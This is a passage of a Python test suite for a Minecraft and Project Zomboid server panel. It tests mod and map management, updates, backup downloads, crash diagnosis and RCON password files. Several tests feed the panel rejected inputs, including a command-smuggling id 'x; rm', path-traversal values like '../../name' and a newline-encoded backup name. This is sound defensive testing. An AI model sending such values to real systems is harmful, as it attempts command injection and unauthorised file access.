            f.write("""[[ "$*" == *"start minecraft.service"* ]] && echo 'required mod "Gone" not found' >> "$FAKE/said"; true\n""")
        self.add(self.BASE)
        self.assertIn("couldn't find Gone", self.apply())
        self.assertTrue(self.ask("/api/state")[1]["job"]["look"])

    def add(self, *ids):
        self.assertEqual(self.finish(self.update(op="add", ids=list(ids))), "ready")

    def apply(self):
        return self.finish(self.ask("/api/zomboid/apply", {"players": 0}))

    def waits(self):
        return {(one["do"], one["name"]) for one in self.page()["pending"]}

    def test_a_link_says_what_it_is(self):
        self.steam.needs[self.TOWN] = [self.BASE]
        status, found = self.update(op="look", text=f"https://steamcommunity.com/sharedfiles/filedetails/?id={self.TOWN}&searchtext=")
        self.assertEqual((status, [(one["name"], one["extra"], one["map"]) for one in found["found"]]), (200, [("Oak Town", False, True), ("Tools", True, False)]))
        self.steam.lists["2000001"] = [self.LAMP, self.OLD]
        self.assertEqual([(one["name"], one["old"]) for one in self.update(op="look", text="?id=2000001")[1]["found"]], [("Better Lamps", False), ("Old One", True)])
        self.assertEqual(self.update(op="look", text="hello")[0], 400)
        self.assertEqual(self.update(op="look", text="?id=9999999")[0], 404)
        status, picture = self.ask(f"/api/zomboid/picture?id={self.LAMP}")
        self.assertEqual((status, picture, self.headers["Content-Type"]), (200, b"\x89PNG small", "image/png"))
        self.assertEqual(self.ask("/api/zomboid/picture?id=../../name")[0], 404)
        self.assertEqual(self.lines(), ("", "", "Muldraugh, KY"))

    def test_add_a_map_and_what_it_needs(self):
        self.put("busy", "")  # the first try fails
        self.add(self.TOWN)
        found = self.page()
        self.assertEqual([(p["kind"], p["need"], p["from"]) for p in found["problems"]], [("missing", "Tools", None)])
        self.assertEqual(self.ask("/api/zomboid/apply", {"players": 0})[0], 422)
        self.add(self.BASE)
        found = self.page()
        self.assertEqual((found["problems"], [m["name"] for m in found["maps"]], self.waits()), ([], ["Oak"], {("add", "Oak Town"), ("add", "Tools")}))
        self.assertEqual(self.lines(), ("", "", "Muldraugh, KY"))  # nothing changes until the restart
        self.assertIn("back online", self.apply())
        self.assertEqual(self.lines(), (f"{self.TOWN};{self.BASE}", "OakTown;Tools", "Oak;Muldraugh, KY"))
        self.assertEqual(sorted(os.listdir(self.content)), [self.TOWN, self.BASE])
        with open(f"{self.base}/server/steamapps/workshop/appworkshop_108600.acf") as f:
            self.assertEqual(f.read().count(self.TOWN), 2)  # so the game doesn't download it again
        self.assertFalse(os.path.exists(f"{self.base}/panel-files/before"))
        self.assertEqual((self.page()["pending"], self.page()["undo"]), ([], True))
        self.do(op="undo")
        self.assertEqual(self.waits(), {("off", "Oak Town"), ("off", "Tools")})
        self.do(op="clear")
        self.assertEqual(self.waits(), set())

    def test_another_map(self):
        names = lambda: [(one["name"], one["now"]) for one in self.page()["worlds"]]  # noqa: E731
        save = "data/Saves/Multiplayer/knox"
        with open(self.ini, "a") as f:
            f.write("ResetID=5\nSeed=old\n")
        with open(f"{self.base}/data/Server/knox_SandboxVars.lua", "w") as f:
            f.write(PZ_LUA)
        self.assertEqual(names(), [("knox", True)])
        for bad in ({"name": ""}, {"name": "x" * 41}, {"name": "a", "seed": "x;y"}, {"name": "a", "seed": "x\ny"}):
            self.assertEqual(self.do(do="world-new", id="", **bad)[0], 400, bad)
        self.assertEqual(self.do(do="world-new", id="", name="Second Town", seed="abc")[0], 200)
        self.assertEqual((self.waits(), self.read(f"{save}/map.bin")), ({("world", "Second Town")}, "world"))
        self.apply()
        self.assertEqual((names(), os.path.exists(f"{self.base}/{save}/map.bin")), ([("Second Town", True), ("knox", False)], False))
        self.assertIn("Seed=abc\n", self.read("data/Server/knox.ini") + "\n")
        self.assertNotIn("ResetID=5\n", self.read("data/Server/knox.ini") + "\n")
        with open(f"{self.base}/data/Server/knox_SandboxVars.lua", "w") as f:
            f.write(PZ_LUA.replace("Zombies = 4", "Zombies = 1"))
        # Undo goes back to the old map, with its own world settings and numbers
        self.do(op="undo")
        self.assertEqual(self.waits(), {("world", "knox")})
        self.apply()
        self.assertEqual((names(), self.read(f"{save}/map.bin")), ([("knox", True), ("Second Town", False)], "world"))
        self.assertEqual(self.read("data/Server/knox_SandboxVars.lua"), PZ_LUA.strip())
        for line in ("ResetID=5", "Seed=old"):
            self.assertIn(line, self.read("data/Server/knox.ini").split("\n"))
        # A start that goes wrong leaves both how they were
        other = self.page()["worlds"][1]["id"]
        self.add(self.BAD)
        self.do(do="world-use", id=other)
        self.assertIn("put everything back", self.apply())
        self.assertEqual((names(), self.read(f"{save}/map.bin")), ([("knox", True), ("Second Town", False)], "world"))
        # The trash, and out of it again
        self.assertEqual(self.do(do="world-remove", id=other)[0], 200)
        self.assertEqual((names(), [(one["id"], one["name"]) for one in self.page()["trash"] if one.get("kind") == "worlds"]), ([("knox", True)], [("world-" + other, "Second Town")]))
        self.assertEqual(self.do(op="restore", id="world-" + other)[0], 200)
        self.assertEqual(names(), [("knox", True), ("Second Town", False)])
        self.assertEqual(self.do(do="world-use", id="../../name")[0], 404)

    def test_a_mod_that_breaks_it_goes_back_out(self):
        self.add(self.LAMP)
        self.apply()
        self.add(self.BAD)
        self.do(do="off", id=self.LAMP)
        said = self.apply()
        self.assertIn("put everything back", said)
        self.assertIn("Tag has no items: lamp", said)
        self.assertEqual(self.lines(), (self.LAMP, "Lamps", "Muldraugh, KY"))
        self.assertEqual(self.read("data/Saves/Multiplayer/knox/map.bin"), "world")  # the bad start had touched it
        self.assertEqual([(i["name"], i["on"], i["wait"]) for i in self.page()["items"]], [("Better Lamps", True, None), ("Bad One", False, None)])
        self.do(do="on", id=self.BAD)  # it can be tried again without downloading it
        self.assertEqual(self.waits(), {("add", "Bad One")})
        self.do(op="clear")
        self.assertEqual([i["name"] for i in self.page()["items"]], ["Better Lamps"])

    def test_vanilla_and_back(self):
        self.add(self.TOWN, self.BASE, self.LAMP)
        self.do(do="off", id=self.LAMP)
        self.apply()
        before = self.lines()
        found = self.do(op="mode", to="plain")[1]
        self.assertEqual((found["mode"], found["next_mode"]), ("modded", "plain"))
        self.assertEqual(self.do(op="mode", to="modded")[1]["pending"], [])
        self.do(op="mode", to="plain")
        self.apply()
        self.assertEqual((self.lines(), self.page()["mode"]), (("", "", "Muldraugh, KY"), "plain"))
        self.do(op="mode", to="modded")
        self.apply()
        self.assertEqual((self.lines(), self.page()["mode"]), (before, "modded"))  # and the one that was off by itself still is
        self.assertEqual([i["name"] for i in self.page()["items"] if not i["on"]], ["Better Lamps"])

    def test_only_the_maps(self):
        self.add(self.LAMP)
        self.assertEqual(self.page()["modes"], ["modded", "plain"])
        self.assertEqual(self.do(op="mode", to="maps")[0], 409)
        self.add(self.TOWN, self.BASE)
        self.apply()
        before = self.lines()
        self.assertEqual(self.page()["modes"], ["modded", "maps", "plain"])
        found = self.do(op="mode", to="maps")[1]  # the town needs the tools, so those stay
        self.assertEqual((found["mode"], found["next_mode"], self.waits()), ("modded", "maps", {("off", "Better Lamps")}))
        self.assertEqual(found["problems"], [])
        self.assertEqual(self.do(op="mode", to="modded")[1]["pending"], [])
        self.do(op="mode", to="maps")
        self.apply()
        maps = self.lines()
        self.assertEqual((sorted(maps[0].split(";")), sorted(maps[1].split(";")), maps[2], self.page()["mode"]), (sorted([self.TOWN, self.BASE]), ["OakTown", "Tools"], "Oak;Muldraugh, KY", "maps"))
        # To vanilla and back to the maps, and everything still knows what was on.
        self.do(op="mode", to="plain")
        self.apply()
        self.assertEqual((self.lines(), self.page()["mode"]), (("", "", "Muldraugh, KY"), "plain"))
        self.do(op="mode", to="maps")
        self.apply()
        self.assertEqual((self.lines(), self.page()["mode"]), (maps, "maps"))
        # Another map comes along in this mode, and the order can change. A mod without one means it's modded.
        self.publish(self.BAD, "Elm", {"42/mod.info": "name=Elm\nid=Elm\n", "common/media/maps/Elm/map.info": "title=Elm\n", "common/media/maps/Elm/10_10.lotheader": ""})
        self.add(self.BAD)
        self.assertEqual((self.page()["next_mode"], self.waits()), ("maps", {("add", "Elm")}))
        self.assertEqual(self.do(do="cancel", id=self.BAD)[1]["next_mode"], "maps")
        self.assertEqual(self.waits(), set())
        self.add(self.BAD)
        self.do(do="maps", order=["Oak", "Elm"])
        self.assertEqual(self.do(do="on", id=self.LAMP)[1]["next_mode"], "modded")
        self.assertEqual(self.do(do="cancel", id=self.LAMP)[1]["next_mode"], "modded")
        self.do(op="clear")
        self.assertEqual((self.page()["next_mode"], self.waits()), ("maps", set()))
        self.add(self.BAD)
        self.do(op="mode", to="modded")
        self.apply()
        self.assertEqual((set(self.lines()[0].split(";")), set(self.lines()[1].split(";")), self.page()["mode"]), ({*before[0].split(";"), self.BAD}, {*before[1].split(";"), "Elm"}, "modded"))
        self.assertEqual(self.do(do="off", id=self.TOWN)[1]["next_mode"], "modded")

    def test_the_trash(self):
        self.add(self.LAMP)
        self.apply()
        self.do(do="remove", id=self.LAMP)
        self.assertEqual(self.page()["trash"], [])
        self.apply()
        found = self.page()
        self.assertEqual((found["items"], [t["name"] for t in found["trash"]]), ([], ["Better Lamps"]))
        self.do(op="restore", id=self.LAMP)
        self.assertEqual((self.waits(), self.page()["trash"]), ({("on", "Better Lamps")}, []))
        self.do(op="clear")
        self.do(do="remove", id=self.LAMP)  # it's off, so this one doesn't wait
        self.assertEqual([t["name"] for t in self.page()["trash"]], ["Better Lamps"])
        self.assertEqual(self.do(op="empty")[1]["trash"], [])
        self.assertEqual(os.listdir(self.content), [])
        self.assertFalse(self.page()["undo"])
        self.assertEqual(self.do(op="restore", id=self.LAMP)[0], 404)
        self.add(self.LAMP)  # Steam's list doesn't say it's still there
        self.assertIn("back online", self.apply())

    def test_updates_wait_until_the_restart(self):
        self.add(self.LAMP)
        self.apply()
        self.assertEqual(self.update(op="get", ids=[self.LAMP])[0], 404)
        self.publish(self.LAMP, "Better Lamps", {"42/mod.info": "name=Better Lamps\nid=Lamps\nmodversion=1.3\n"}, when=2000)
        self.assertEqual([i["update"] for i in self.update(op="check")[1]["items"]], [True])
        self.assertEqual(self.finish(self.update(op="get", ids=[self.LAMP])), "ready")
        item, = self.page()["items"]
        self.assertEqual((item["update"], item["wait"], item["mods"][0]["version"]), (False, "update", "1.3"))
        self.do(do="cancel", id=self.LAMP)
        item, = self.page()["items"]
        self.assertEqual((item["update"], item["wait"], item["mods"][0]["version"]), (True, None, "1.2"))
        self.finish(self.update(op="get", ids=[self.LAMP]))
        self.assertIn("back online", self.apply())
        item, = self.page()["items"]
        self.assertEqual((item["update"], item["wait"], item["mods"][0]["version"]), (False, None, "1.3"))

    def test_an_update_that_breaks_it_turns_that_mod_off(self):
        self.add(self.LAMP, self.BASE)
        self.apply()
        self.publish(self.LAMP, "Better Lamps", {"42/mod.info": "name=Better Lamps\nid=Lamps\n"}, when=2000)
        self.update(op="check")
        self.finish(self.update(op="get", ids=[self.LAMP]))
        with open(f"{self.dir}/hook") as f:  # now it's this version that doesn't start
            hook = f.read()
        self.put("hook", hook.replace("grep -q '^Mods=.*Bad'", "grep -q '^Mods=.*Lamps'"))
        said = self.apply()
        self.assertIn("Better Lamps is off now", said)
        self.assertIn("online again", said)
        self.assertEqual(self.lines(), (self.BASE, "Tools", "Muldraugh, KY"))
        self.assertEqual(self.read("data/Saves/Multiplayer/knox/map.bin"), "world")

    def test_a_new_version_of_the_game(self):
        self.add(self.LAMP)
        self.apply()
        self.assertIsNone(self.update(op="check")[1]["upgrade"])
        self.put("newest", "101")
        self.assertEqual(self.update(op="check")[1]["upgrade"]["build"], "101")
        self.assertEqual(self.finish(self.update(op="prepare")), "ready")
        self.assertEqual((self.read("server/version"), self.page()["next"]["build"]), ("old", "101"))
        self.assertIn("back online", self.apply())
        self.assertEqual((self.read("server/version"), os.listdir(self.content), self.page()["next"]), ("new", [self.LAMP], None))
        # And one that doesn't start goes back.
        self.put("newest", "102")
        self.update(op="check")
        self.finish(self.update(op="prepare"))
        self.add(self.BAD)
        self.assertIn("put everything back", self.apply())
        self.assertIn('"101"', self.read("server/steamapps/appmanifest_380870.acf"))
        self.assertEqual((os.listdir(self.content), self.lines()[1]), ([self.LAMP], "Lamps"))

    def test_the_order_of_maps(self):
        self.publish(self.BAD, "Elm", {"42/mod.info": "name=Elm\nid=Elm\n", "common/media/maps/Elm/map.info": "title=Elm\n", "common/media/maps/Elm/10_10.lotheader": ""})
        self.add(self.TOWN, self.BASE, self.BAD)
        self.apply()
        self.assertEqual([(m["id"], m["over"]) for m in self.page()["maps"]], [("Oak", ["Elm"]), ("Elm", [])])
        self.assertEqual(self.do(do="maps", order=["Elm", "Oak"])[0], 200)
        self.assertEqual(self.waits(), {("order", "the order of the maps")})
        for bad in (["Elm"], ["Elm", "Oak", "x"], "Elm", ["Elm", "../x"]):
            self.assertEqual(self.do(do="maps", order=bad)[0], 409, bad)
        self.apply()
        self.assertEqual(self.lines()[2], "Elm;Oak;Muldraugh, KY")

    def test_what_isnt_for_this_game(self):
        self.assertIn("made for build 41", self.finish(self.update(op="add", ids=[self.OLD])))
        self.assertIn("doesn't have", self.finish(self.update(op="add", ids=["9999999"])))
        self.assertEqual(self.update(op="add", ids=["x; rm", 5])[0], 400)
        self.assertEqual((self.page()["items"], self.page()["pending"]), ([], []))
        self.assertEqual(self.ask("/api/zomboid/apply", {"players": 0})[0], 409)
        for bad in ({"do": "on", "id": "../x"}, {"do": "add", "ids": [self.LAMP]}, {"do": "fly"}):
            self.assertEqual(self.do(**bad)[0], 404, bad)
        for op in ("arm", "back", "settled"):  # only the panel itself asks for these
            self.assertGreaterEqual(self.do(op=op)[0], 400, op)
        self.assertEqual(os.listdir(f"{self.base}/steam/workshop/steamapps/workshop/content/108600"), [])

    def test_only_the_owner(self):
        _, code = self.ask("/api/helpers", {"do": "add", "name": "Mod", "role": "moderator"})
        self.cookie = ""
        self.ask("/api/join", {"code": code["code"], "password": "a long password"})
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertEqual(self.do(op="mode", to="plain")[0], 403)
        self.assertEqual(self.update(op="add", ids=[self.LAMP])[0], 403)
        self.assertEqual(self.ask(f"/api/zomboid/picture?id={self.LAMP}")[0], 403)


for _name in ("launch", "stop", "put", "calls", "ask", "sign_in"):
    setattr(ZomboidModsTest, _name, getattr(PanelTest, _name))


class DownloadTest(unittest.TestCase):
    """Downloading a backup: the real panel and the real script, with this test in systemd's place between them."""
    more_env = {}

    def settings(self, config):
        config["servers"][0]["download_socket"] = os.path.join(self.dir, "download.sock")

    def setUp(self):
        PanelTest.setUp(self)
        for folder in ("backups", "kept-backups"):
            os.makedirs(f"{self.dir}/mc/{folder}")
        self.data = os.urandom(700_000)
        for name, data in (("backups/server-2026-12-18-12-00", self.data), ("kept-backups/server-2026-12-18-09-26", b"kept"), ("backups/server-2026-12-19-12-00", b"unchecked")):
            with open(f"{self.dir}/mc/{name}.tar.gz", "wb") as f:
                f.write(data)
            if data != b"unchecked":
                self.put(f"mc/{name}.tar.gz.sha256", "x")

    def listen(self):
        listener = socket.socket(socket.AF_UNIX)
        listener.bind(f"{self.dir}/download.sock")
        listener.listen()
        self.addCleanup(listener.close)

        def serve():
            while True:
                try:
                    conn, _ = listener.accept()
                except OSError:
                    return
                with conn:
                    subprocess.run([f"{ROOT}/deploy/download-backup.sh"], stdin=conn, stdout=conn, env={"PATH": "/usr/bin:/bin", "MC_BASE": f"{self.dir}/mc"})
        threading.Thread(target=serve, daemon=True).start()

    def test_the_owner_gets_the_whole_file(self):
        get = lambda ident: self.ask(f"/api/minecraft/download?backup={ident}")  # noqa: E731
        self.assertEqual(get("2026-12-18-12-00")[0], 401)
        self.sign_in()
        self.assertNotIn("download", self.ask("/api/state")[1]["can"])
        self.assertEqual(get("2026-12-18-12-00")[0], 404)
        self.listen()
        self.assertIn("download", self.ask("/api/state")[1]["can"])
        self.assertEqual(get("2026-12-18-12-00"), (200, self.data))
        self.assertEqual((self.headers["Content-Disposition"], self.headers["Content-Length"]), ('attachment; filename="server-2026-12-18-12-00.tar.gz"', "700000"))
        self.assertEqual(get("2026-12-18-09-26"), (200, b"kept"))
        for bad in ("2026-12-19-12-00", "", "../../x", "2026-12-18-12-00%0Ax"):
            self.assertEqual(get(bad)[0], 404, bad)
        self.put("list", "server-2026-12-19-12-00.tar.gz 9\n")
        self.assertEqual(get("2026-12-19-12-00")[0], 502)  # the script checks for itself
        os.remove(f"{self.dir}/mc/backups/server-2026-12-18-12-00.tar.gz")
        _, code = self.ask("/api/helpers", {"do": "add", "name": "Mod", "role": "moderator"})
        self.cookie = ""
        self.ask("/api/join", {"code": code["code"], "password": "a long password"})
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertEqual(get("2026-12-18-09-26")[0], 403)

    def test_zomboids_units_are_the_same(self):
        for ours, theirs in (("classypanel-download@.service", "classypanel-zomboid-download@.service"), ("classypanel-download.socket", "classypanel-zomboid-download.socket"),
                             ("zomboid/classypanel-zomboid-download@.service", "classypanel-zomboid-copies@.service"), ("zomboid/classypanel-zomboid-download.socket", "classypanel-zomboid-copies.socket")):
            lines = []
            for path in (f"{ROOT}/deploy/{ours}", f"{ROOT}/deploy/zomboid/{theirs}"):
                with open(path) as f:
                    lines.append([line for line in f if not line.startswith(("#", "Description=", "Environment=", "User=", "InaccessiblePaths=", "ListenStream=", "ExecStart=/opt/classypanel/", "SocketUser="))])
            self.assertEqual(*lines)

    def test_never_at_the_friends_door(self):
        self.assertIsNone(panel.DOOR_GETS.fullmatch("/api/minecraft/download"))


for name in ("launch", "stop", "put", "ask", "sign_in", "calls"):
    setattr(DownloadTest, name, vars(PanelTest)[name])


class TroubleTest(unittest.TestCase):
    """Which servers get a light next to the menu of servers: only one that needs someone."""

    def test_only_what_nobody_asked_for(self):
        now, server = time.monotonic(), {"id": "minecraft"}
        one = types.SimpleNamespace(silent={}, fell={"minecraft": "a1"}, why={"minecraft": {"time": 5}}, falls={}, busy=lambda server: False)
        up = lambda ago, **more: {"ActiveState": "active", "InvocationID": "b1", "ActiveEnterTimestampMonotonic": str(int((now - ago) * 1e6)), **more}  # noqa: E731
        look = lambda info: (panel.Panel.trouble(one, server, info) or {}).get("status")  # noqa: E731
        for info in (up(900), {**up(900), "InvocationID": ""}, {"ActiveState": "inactive", "InvocationID": "b1"}, {"ActiveState": "inactive"}, {"ActiveState": "activating", "NRestarts": "0"}, {"ActiveState": "deactivating"}, {}):
            self.assertIsNone(look(info), info)  # on, stopped by someone, or on its way because someone asked
        self.assertEqual(panel.Panel.trouble(one, server, {"ActiveState": "failed"}), {"status": "crashed", "crash": 5})
        self.assertEqual(look({"ActiveState": "inactive", "InvocationID": "a1"}), "crashed")  # it looked like a normal stop
        self.assertEqual(look({"ActiveState": "activating", "NRestarts": "1"}), "starting")  # systemd starts it again
        one.silent["minecraft"] = "b1", now - 60
        self.assertIsNone(look(up(100)))  # a normal start takes a while
        self.assertEqual((look(up(100, NRestarts="1")), look(up(900))), ("starting", "not answering"))
        self.assertIsNone(look({**up(900), "InvocationID": "c1"}))  # that was another run
        one.silent["minecraft"] = "b1", time.monotonic()
        self.assertIsNone(look(up(900)))  # one missed answer is a hiccup
        one.silent, one.falls = {"minecraft": ("b1", now - 60)}, {"minecraft": [time.monotonic()]}
        self.assertEqual(look(up(100)), "starting")  # the panel started it again
        one.busy = lambda server: True
        self.assertIsNone(look({"ActiveState": "failed"}))  # someone is at it


class NewPanelUnitsTest(unittest.TestCase):
    """What install.sh starts on a computer without a server can't need the server's folder: systemd refuses a hidden path that isn't there."""

    def test_no_server_folder_needed(self):
        for name in ("classypanel-updates.service", "classypanel-router.service", "classypanel-lists@.service", "minecraft-doorman.service"):
            with open(f"{ROOT}/deploy/{name}") as f:
                self.assertIn(re.findall(r"^InaccessiblePaths=(.*)$", f.read(), re.M), (["-@BASE@"], ["@BASES@"]), name)  # render.py puts a - before each of @BASES@


class SaveStateTest(unittest.TestCase):
    """What the panel keeps for after a restart."""

    def test_two_at_once(self):
        """Two that save the same file at the same moment never leave half of it, and neither stops."""
        folder = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, folder)
        wrong = []

        def save(size):
            try:
                for _ in range(200):
                    panel.save_state("x.json", {"who": str(size) * size})
            except Exception as error:  # noqa: BLE001
                wrong.append(error)

        with unittest.mock.patch.object(panel, "SESSION_FILE", f"{folder}/sessions.json"), contextlib.redirect_stderr(io.StringIO()) as said:
            threads = [threading.Thread(target=save, args=(size,)) for size in (1, 5000, 9)]
            for thread in threads:
                thread.start()
            while any(thread.is_alive() for thread in threads):
                with contextlib.suppress(FileNotFoundError), open(f"{folder}/x.json") as f:
                    json.load(f)
            for thread in threads:
                thread.join()
        self.assertEqual((wrong, said.getvalue(), os.listdir(folder)), ([], "", ["x.json"]))


class PasswordsTest(unittest.TestCase):
    """deploy/classypanel-passwords.service: each game's console password, read as that game's user, for systemd to hand to the panel."""

    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.dir)
        os.mkdir(f"{self.dir}/out")
        self.servers = []
        for ident, kind in (("minecraft", None), ("minecraft2", None), ("zomboid", "zomboid"), ("zomboid2", "zomboid")):
            self.servers.append({"id": ident, "unit": f"{ident}.service", "user": ident, "base": f"{self.dir}/{ident}", "rcon_credential": f"{ident}-rcon", **({"players": kind} if kind else {})})
            path = self.path(ident)
            os.makedirs(os.path.dirname(path))
            with open(path, "w") as f:
                f.write(f"secret of {ident}\n")

    def path(self, ident):
        return f"{self.dir}/{ident}/{'' if ident.startswith('zomboid') else 'tools/'}rcon.pass"

    def run_it(self, servers=None):
        with open(f"{self.dir}/servers.json", "w") as f:
            json.dump({"servers": self.servers if servers is None else servers}, f)
        ran = subprocess.run([sys.executable, "-I", f"{ROOT}/app/passwords.py"], capture_output=True, text=True, timeout=30,
                             env={"PATH": "/usr/bin:/bin", "CLASSYPANEL_CONFIG": f"{self.dir}/servers.json", "CLASSYPANEL_PASSWORDS": f"{self.dir}/out"})
        found = {}
        for name in os.listdir(f"{self.dir}/out"):
            self.assertEqual(os.stat(f"{self.dir}/out/{name}").st_mode & 0o777, 0o600, name)
            with open(f"{self.dir}/out/{name}") as f:
                found[name] = f.read()
        return ran, found

    def test_each_has_its_own(self):
        ran, found = self.run_it()
        self.assertEqual((ran.returncode, ran.stdout, ran.stderr), (0, "", ""))
        self.assertEqual(found, {f"{ident}-rcon": f"secret of {ident}\n" for ident in ("minecraft", "minecraft2", "zomboid", "zomboid2")})

    def test_one_that_cant_be_read_is_empty(self):
        os.remove(self.path("minecraft2"))
        os.remove(self.path("zomboid"))
        os.mkfifo(self.path("zomboid"))  # nobody ever writes in it
        with open(self.path("zomboid2"), "w") as f:
            f.write("x" * 5000)
        ran, found = self.run_it()
        self.assertEqual(ran.returncode, 0, ran.stderr)
        self.assertEqual((found["minecraft-rcon"], found["minecraft2-rcon"], found["zomboid-rcon"], len(found["zomboid2-rcon"])), ("secret of minecraft\n", "", "", 1000))
        self.assertIn("password of minecraft2 can't be read", ran.stdout)

    def test_nothing_outside_its_folder_is_written(self):
        ran, found = self.run_it([{**self.servers[0], "rcon_credential": "../up"}, {**self.servers[1], "unit": None}, {"id": "zomboid", "tab": "zomboid", "unit": None}])  # like a game that isn't installed
        self.assertEqual((ran.returncode, found), (0, {"minecraft2-rcon": ""}))
        self.assertFalse(os.path.exists(f"{self.dir}/up"))

    def test_the_panel_only_gets_these_copies(self):
        """Every password that systemd hands over comes from that folder: it would follow a link in a game's own folder."""
        seen = 0
        for folder, _, names in os.walk(f"{ROOT}/deploy"):
            for name in names:
                if name.endswith((".service", ".conf")):
                    with open(os.path.join(folder, name)) as f:
                        text = f.read()
                    for ident, path in re.findall(r"^LoadCredential=([^:\n]*rcon[^:\n]*):(.*)$", text, re.M):
                        seen += 1
                        self.assertEqual(path, f"/run/classypanel-passwords/{ident}", name)
                        self.assertIn(f"\nSetCredential={ident}:none\n", text, name)  # or the panel wouldn't start without it
        self.assertEqual(seen, 3)


# From a real server that a small made-up mod brought down.
CRASH_REPORT = """---- Minecraft Crash Report ----
// Oh - I know what I did wrong!

Time: 2026-12-28 14:13:55
Description: Exception in server tick loop

java.lang.NullPointerException: Cannot invoke "String.length()" because "<local1>" is null
\tat knot//com.example.weathertools.Main.tick(Main.java:7)
\tat knot//net.minecraft.server.MinecraftServer.handler$zha000$fabric-lifecycle-events-v1$onEndTick(MinecraftServer.java:3946)
\tat knot//net.minecraft.server.MinecraftServer.tickServer(MinecraftServer.java:1013)
\tat java.base/java.lang.Thread.run(Thread.java:1474)


A detailed walkthrough of the error, its code path and all known details is as follows:
---------------------------------------------------------------------------------------
"""
STUCK_REPORT = """---- Minecraft Crash Report ----
Description: Watching Server

java.lang.Error: Watchdog (Watching Server)
\tat java.base@25.0.5.1/java.lang.Thread.sleepNanos0(Native Method)
\tat java.base@25.0.5.1/java.lang.Thread.sleep(Thread.java:540)
\tat knot//com.example.weathertools.Main.tick(Main.java:7)
\tat knot//com.example.weathertools.Main$$Lambda/0x000000001de7df68.onEndTick(Unknown Source)
\tat knot//net.minecraft.server.MinecraftServer.tickServer(MinecraftServer.java:1013)

"""


class CrashTest(unittest.TestCase):
    """Why a server crashed, from what real ones wrote down."""

    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.dir)
        self.mods = []
        for ident, name, inside in (("weathertools", "Weather Tools", "com/example/weathertools/Main.class"), ("lithium", "Lithium", "net/caffeinemc/lithium/Mod.class")):
            with zipfile.ZipFile(f"{self.dir}/{ident}.jar", "w") as z:
                z.writestr(inside, b"")
            self.mods.append({"file": ident + ".jar", "name": name, "id": ident, "kind": "mods"})

    def why(self, log="", report="", result=""):
        return crash.explain(log.splitlines(), report, self.mods, [f"{self.dir}/{m['file']}" for m in self.mods], result)

    def test_a_mod(self):
        found = self.why(report=CRASH_REPORT)
        self.assertEqual((found["kind"], found["title"], found["mod"]["file"]), ("mod", "probably because of Weather Tools", "weathertools.jar"))
        self.assertEqual(found["details"][0], "Exception in server tick loop")

    def test_a_mod_inside_a_mod(self):
        with zipfile.ZipFile(f"{self.dir}/weathertools.jar") as z:
            z.extractall(f"{self.dir}/x")
        inner = io.BytesIO()
        with zipfile.ZipFile(inner, "w") as z:
            z.writestr("com/example/weathertools/Main.class", b"")
        with zipfile.ZipFile(f"{self.dir}/weathertools.jar", "w") as z:
            z.writestr("META-INF/jars/lib.jar", inner.getvalue())
        self.assertEqual(self.why(report=CRASH_REPORT)["mod"]["name"], "Weather Tools")

    def test_a_piece_of_a_mod_in_minecrafts_own_code(self):
        report = CRASH_REPORT.replace("knot//com.example.weathertools.Main.tick(Main.java:7)", "knot//net.minecraft.world.Level.handler$zfa000$lithium$tick(Level.java:9)")
        self.assertEqual(self.why(report=report)["mod"]["name"], "Lithium")

    def test_nobody_is_blamed_without_a_reason(self):
        for changed in (CRASH_REPORT.replace("com.example.weathertools", "net.minecraft.world"), CRASH_REPORT.replace("com.example.weathertools", "org.unknown.thing")):
            found = self.why(report=changed)
            self.assertEqual((found["kind"], found.get("mod")), ("unknown", None))
        far = CRASH_REPORT.replace("\tat knot//com.example", "\tat java.base/java.util.HashMap.get(HashMap.java:1)\n" * 8 + "\tat knot//com.example", 1)
        self.assertNotIn("mod", self.why(report=far))
        self.assertEqual(self.why()["title"], "it didn't write down why")

    def test_caused_by_goes_first(self):
        report = CRASH_REPORT.replace("com.example.weathertools", "net.minecraft.world").replace("\n\n\nA detailed", "\nCaused by: java.lang.Error: x\n\tat knot//com.example.weathertools.Main.a(Main.java:1)\n\t... 9 more\n\n\nA detailed")
        self.assertEqual(self.why(report=report)["mod"]["name"], "Weather Tools")

    def test_it_got_stuck(self):
        found = self.why(report=STUCK_REPORT)
        self.assertEqual((found["kind"], found["text"]), ("stuck", "it was waiting for Weather Tools, and didn't go on."))

    def test_the_rest(self):
        for kind, log, result in (("pc-memory", "", "oom-kill"), ("memory", "java.lang.OutOfMemoryError: Java heap space", ""), ("disk", "java.io.IOException: No space left on device", ""),
                                  ("java", "# A fatal error has been detected by the Java Runtime Environment:", ""), ("port", "[1:2:3] [Server thread/WARN]: **** FAILED TO BIND TO PORT!", "")):
            self.assertEqual(self.why(log, result=result)["kind"], kind)

    def test_what_a_player_says_is_no_reason(self):
        for said in ("java.lang.OutOfMemoryError", "No space left on device", "FAILED TO BIND TO PORT", "A single server tick took", "Incompatible mods found"):
            self.assertEqual(self.why(f"[12:00:00] [Server thread/INFO]: <bob> {said}\n[12:00:01] [Server thread/INFO]: [Not Secure] <bob> {said}")["kind"], "unknown", said)

    def test_mods_that_do_not_start(self):
        found = self.why("""[14:15:01] [main/ERROR]: Failed to start the minecraft server
java.lang.RuntimeException: Could not execute entrypoint stage 'main' due to errors, provided by 'weathertools' at 'com.example.weathertools.Main'!""")
        self.assertEqual((found["title"], found["mod"]["file"]), ("Weather Tools couldn't start", "weathertools.jar"))
        found = self.why("""[14:17:45] [main/ERROR]: Incompatible mods found!
net.fabricmc.loader.impl.FormattedException: Some of your mods are incompatible with the game or each other!
A potential solution has been determined, this may resolve your problem:
\t - Install cloth-config, version 20 or later.
More details:
\t - Mod 'Needy' (needy) 1.0.0 requires version 20 or later of cloth-config, which is missing!
\tat net.fabricmc.loader.impl.FormattedException.ofLocalized(FormattedException.java:51)""")
        self.assertEqual((found["kind"], found["text"], len(found["details"])), ("mods", "minecraft suggests: Install cloth-config, version 20 or later.", 2))


class FirstInstallTest(unittest.TestCase):
    """The line in the readme only installs a release that's signed with the release key."""

    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.dir)
        self.env = {**os.environ, "HOME": f"{self.dir}/home", "PATH": f"{self.dir}/bin:{os.environ['PATH']}", "GIT_CONFIG_GLOBAL": "/dev/null",
